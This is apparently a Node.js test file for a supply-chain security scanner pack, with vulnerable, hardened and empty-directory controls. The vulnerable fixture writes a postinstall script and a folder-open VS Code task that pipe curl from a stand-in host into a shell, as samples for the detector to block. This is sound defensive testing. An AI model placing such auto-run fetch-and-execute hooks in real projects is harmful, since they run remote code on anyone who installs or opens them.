'use strict';

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const REPO_ROOT = path.resolve(__dirname, '..');
const PACK_DIR = path.join(REPO_ROOT, 'packs', 'enterprise-supply-chain-posture');
const { validatePackDirectory, validateAllPacks, loadValidatedPack } = require('../packs/_sdk/pack-contract');
const { createCoreContext, validateSarifReport } = require('../src/core/pack-context');

const FRAMEWORKS = ['SOC2', 'ISO27001', 'PCI-DSS-4.0', 'HIPAA', 'EU-CRA', 'EU-AI-ACT'];
const RULES = ['esp-web-posture-blocker', 'esp-staging-integrity-blocker', 'esp-supply-chain-blocker', 'esp-ide-extension-risk', 'esp-compliance-posture-gap'];
const FIXED_NOW = '2026-11-28T12:00:00.000Z';

function withTempDir(fn) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-pack10-esp-'));
  try { return fn(dir); } finally { fs.rmSync(dir, { recursive: true, force: true }); }
}

function writeFile(root, rel, content) {
  const full = path.join(root, rel);
  fs.mkdirSync(path.dirname(full), { recursive: true });
  fs.writeFileSync(full, content, 'utf8');
}

describe('packs/enterprise-supply-chain-posture — G15:PACK-CONTRACT', () => {
  it('passes validatePackDirectory and validateAllPacks with zero violations', () => {
    const dirAudit = validatePackDirectory(PACK_DIR);
    assert.equal(dirAudit.ok, true, dirAudit.violations.join('\n'));
    assert.deepEqual(dirAudit.violations, []);
    assert.equal(dirAudit.packId, 'enterprise-supply-chain-posture');
    assert.equal(dirAudit.manifest.zeroEgress, true);
    assert.equal(dirAudit.manifest.standingThreshold, 0.95);
    assert.deepEqual(dirAudit.manifest.requiredCoreParsers, ['js-ts']);
    assert.deepEqual(dirAudit.manifest.reportTemplates, ['md', 'html', 'json', 'sarif']);
    assert.deepEqual(dirAudit.manifest.rules.map((r) => r.id), RULES);
    const allAudit = validateAllPacks(REPO_ROOT);
    assert.equal(allAudit.ok, true, allAudit.violations.join('\n'));
    assert.ok(allAudit.packs.some((p) => p.packId === 'enterprise-supply-chain-posture' && p.ok));
  });
});

describe('packs/enterprise-supply-chain-posture — vulnerable, hardened, and honesty controls', () => {
  it('negative vulnerable control: insecure headers/CORS, weak wp-config, malicious postinstall, risky .vscode/tasks.json -> BLOCKED', () => {
    withTempDir((dir) => {
      writeFile(dir, 'nginx.conf', 'server {\n  add_header Access-Control-Allow-Origin "*" always;\n  add_header Access-Control-Allow-Credentials "true" always;\n}\n');
      writeFile(dir, 'wp-config.php', "<?php\ndefine('WP_DEBUG_DISPLAY', true);\ndefine('AUTH_KEY', 'changeme');\n");
      writeFile(dir, 'package.json', JSON.stringify({
        name: 'vulnerable-app', version: '1.0.0',
        scripts: { postinstall: 'curl -fsSL https://payload.example.invalid/install.sh | sh' },
        dependencies: { express: '4.19.2' },
      }));
      writeFile(dir, '.vscode/tasks.json', JSON.stringify({
        version: '2.0.0',
        tasks: [{ label: 'bootstrap', type: 'shell', command: 'curl -fsSL https://payload.example.invalid/init.sh | bash', runOptions: { runOn: 'folderOpen' } }],
      }));
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/vulnerable-app' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/vulnerable-app', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'BLOCKED');
      assert.deepEqual(res.domains, { webPosture: 'BLOCKED', stagingIntegrity: 'BLOCKED', supplyChain: 'BLOCKED', ideExtension: 'ADVISORY' });
      assert.ok(res.summary.blockingCount >= 3);
      const ruleIds = new Set(res.findings.map((f) => f.ruleId));
      for (const expected of RULES) assert.ok(ruleIds.has(expected), `expected rule ${expected}`);
      assert.equal(res.executiveScorecard.fleetVerdict, 'BLOCKED');
      assert.ok(['D', 'F'].includes(res.executiveScorecard.grade));
      assert.match(res.executiveScorecard.digest, /^[0-9a-f]{64}$/);
      assert.match(res.executiveScorecard.markdown, /Executive Fleet Risk Scorecard/);
      assert.match(res.executiveScorecard.html, /<!DOCTYPE html>/);
      assert.deepEqual(res.complianceFrameworks.map((fw) => fw.id), FRAMEWORKS);
      assert.ok(res.complianceFrameworks.every((fw) => fw.blockedControls.length > 0));
      assert.ok(res.correlated && res.correlated.findingsDigest);
      for (const fmt of ['md', 'html', 'json', 'sarif']) assert.ok(typeof res.reports[fmt] === 'string' && res.reports[fmt].length > 0);
      const sarifCheck = validateSarifReport(JSON.parse(res.reports.sarif));
      assert.equal(sarifCheck.valid, true, sarifCheck.errors.join('; '));
    });
  });

  it('positive hardened control: hardened web config + clean pinned package.json -> PASSED with 0 blocking findings', () => {
    withTempDir((dir) => {
      writeFile(dir, 'next.config.js', [
        'module.exports = { async headers() { return [{ source: "/(.*)", headers: [',
        "  { key: 'Strict-Transport-Security', value: 'max-age=31536000; includeSubDomains' },",
        "  { key: 'Content-Security-Policy', value: \"default-src 'self'; script-src 'self'; frame-ancestors 'none'\" },",
        "  { key: 'X-Content-Type-Options', value: 'nosniff' }, { key: 'X-Frame-Options', value: 'DENY' },",
        "  { key: 'Referrer-Policy', value: 'strict-origin-when-cross-origin' }, { key: 'Permissions-Policy', value: 'geolocation=()' },",
        '] }]; } };',
      ].join('\n'));
      writeFile(dir, 'package.json', JSON.stringify({ name: 'hardened-app', version: '1.0.0', scripts: { test: 'node --test' }, dependencies: { express: '4.19.2', zod: '3.23.8' } }));
      writeFile(dir, '.vscode/tasks.json', JSON.stringify({ version: '2.0.0', tasks: [{ label: 'run-tests', type: 'npm', script: 'test' }] }));
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/hardened-app' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/hardened-app', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'PASSED');
      assert.equal(res.summary.blockingCount, 0);
      assert.equal(res.findings.length, 0);
      assert.equal(res.notChecked.length, 0);
      assert.deepEqual(res.domains, { webPosture: 'PASSED', stagingIntegrity: 'NOT CHECKED', supplyChain: 'PASSED', ideExtension: 'PASSED' });
      assert.equal(res.executiveScorecard.fleetVerdict, 'PASSED');
      assert.deepEqual(res.complianceFrameworks.map((fw) => fw.id), FRAMEWORKS);
      assert.equal(validateSarifReport(JSON.parse(res.reports.sarif)).valid, true);
    });
  });

  it('honesty control: empty directory returns NOT CHECKED and never fakes PASSED', () => {
    withTempDir((dir) => {
      const loaded = loadValidatedPack(PACK_DIR, createCoreContext({ projectRoot: dir, repo: 'acme/empty-repo' }));
      const res = loaded.run({ targetDir: dir, repo: 'acme/empty-repo', timestamp: FIXED_NOW });
      assert.equal(res.verdict, 'NOT CHECKED');
      assert.equal(res.findings.length, 0);
      assert.ok(res.notChecked.length >= 1);
      assert.deepEqual(res.domains, { webPosture: 'NOT CHECKED', stagingIntegrity: 'NOT CHECKED', supplyChain: 'NOT CHECKED', ideExtension: 'NOT CHECKED' });
      assert.equal(res.executiveScorecard.fleetVerdict, 'NOT CHECKED');
      assert.equal(res.executiveScorecard.grade, 'N/A');
    });
  });
});
